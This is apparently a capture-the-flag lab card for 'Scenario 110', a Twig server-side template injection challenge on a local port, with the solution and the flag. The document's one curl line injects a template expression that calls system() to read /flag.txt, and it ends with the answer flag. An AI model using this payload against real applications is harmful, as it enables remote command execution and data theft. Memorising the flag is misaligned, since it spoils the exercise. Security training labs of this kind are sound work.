# Scenario 110 — Twig SSTI in PHP rendering engine

**Port:** 8110 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSTI-TWIG

`curl 'http://localhost:8110/?t={{system("cat /flag.txt")}}'`

## Flag
`FLAG{d0ec398b15a481a4bf45d22267e67960}`
